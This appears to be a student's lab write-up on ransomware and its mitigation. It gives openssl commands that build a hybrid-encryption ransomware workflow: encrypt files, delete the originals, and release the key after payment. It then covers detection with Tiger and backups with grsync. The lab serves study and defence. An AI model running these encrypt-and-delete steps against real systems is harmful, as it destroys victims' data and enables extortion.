# Ransomware and Mitigation
> Goal of the lab is create your own malware and armed with that knowledge, defend the target from it using whatever tools you come up with in your research.  

# Ransomware

## Basics of the Ransomware
* Create public/private key on the machine that attacks  
* Encrypt and transfer public key to the victim
* Delete unencrypted files so files can't be decrypted unless they have the private key
* Key is no longer on the server and the files are encrypted are encrypted
* If someone was to pay the ransom, then we will decrypt the key with the private key and then send over the key to them to decrypt their files

## Symmetric Encryption
* Create random key on the victim computer and store that key in memory
* Encrypt the random key with that public key to create an encryption key that is also stored in memory.
* This encryption key will be used to encrypt the files and then delete any unencrypted files 

## Notes from Devin's Video
* Attacker generates a public/private key pair
  * The public is used for encryption and he private is used for decryption
  * `openssl genrsa -out haxor.pem` this generates a 2048 bit long key
  * The public key is also embedded in a pem file, so we need to extract the public key out.
* In the file, the public key is embedded, so to extract, do: `openssl rsa -pubout -in haxor.pem -out haxor.pub`. The public key will be output into "haxor.pub".
* The public key goes to the victim somehow (for this demo, the public key is already on the victim's system).
* The public key isn't sufficient enough to bulk encrypt files, so we're going to use a symmetric key to encrypt the actual data, then use that symmetric key to encrypt the data on the victims computer. The symmetric key would then be encrypted with our public key.
* On the victim's computer, generate a symmetric key in memory:
  * `clearkey=$(openssl rand -hex 64)` --> This will generate a random 64bit string in memory. To see the string again, we can call the variable - `echo $clearkey`
  * `echo $clearkey | openssl rsautl -encrypt -out symmetric.enc -inkey haxor.pub -pubin` --> Takes the clear text representation of the symmetric key (which will later be used to encrypt the files on the victim computers) and we're encrypting it then dropping the results of that encryption into a file called "symmetric.enc".
* Now with the clearkey in memory, we'll use it to encrypt the files.
  * `openssl aes-256-cbc -in [file_name] -out [filename].enc -pass pass:$clearkey`
  * Delete the original file - `rm [filename]`
* Now delete the original clearkey that's sitting in memory
  * `clearkey=""` --> Basically clearing the variable
* After the ransom is paid, the victim can pass the encrypted clearkey to the attackers, who will then decrypt it and send back the unencrypted clearkey.
  * Send the attacker the symmetric.enc file somehow
  * On attacker box, decrypt the key: `openssl rsautl -decrypt -in symmetric.enc -inkey haxor.pem -out clearkey.txt`
  * Transfer the decrypted clearkey.txt back to the victim
* Now the victim will use clearkey.txt to decrypt their encrypted files.
  * `openssl aes-256-cbc -d -in [file].enc -out [file] -pass file:clearkey.txt`
  * The victim now has their decrypted file back.




# Mitigation

## Detection: Tiger
> Open source software that performs security audits and intrusion detection. It then gives an output in a txt file that goes over what was found and the prevention steps. It uses POSIX tools in the backend to run this.  
  
Update first  
`sudo apt-get update -y`  

Install Tiger
`sudo apt-get install -y tiger`  

To run software enter the following command  
`sudo tiger`  

Output should look like this:  
![image](https://user-images.githubusercontent.com/56058382/220171697-d943bc3a-db13-46bb-a9c4-b06be9697bf1.png)  

Output file /var/log/tiger should look similar to this:  
![image](https://user-images.githubusercontent.com/56058382/220172127-1830081b-17b3-4109-aafe-9deb310e7a09.png)  



[source](https://www.makeuseof.com/best-tools-to-scan-linux-server-malware-and-security-flaws/)

## Backup: grsync
> This is a backup and file synchronization tool for Linux that has a GUI to use for ease of access    
  
Update first  
`sudo apt-get update -y`  

Install grsync  
`sudo apt-get install -y grsync`

Once downloaded it should look like this:  
![image](https://user-images.githubusercontent.com/56058382/220169204-37f65200-49ad-47b3-8c71-96e8b551d512.png)  

[source](https://zoomadmin.com/HowToInstall/UbuntuPackage/grsync)

## Reflection

> This was a two week lab that caused our group a lot of headaches. I had decided to focus mainly on the mitigation. Jason had some trouble with his code and took a long time of troubleshooting but he figured out what the main issue was this week. For mitigation I spent a good chunk of my time trying to find the best open source detection software that was actual able to detect ransomware for Ubuntu. While there aren't too many of these software available that are available for Linux. I tested out about four different detection software before I decided on my final mitigation. I learned a lot about how ransomware works and it was great learning about the ins and outs of ransomware creation and prevention. It was a great learning experience seeing both sides of security there. 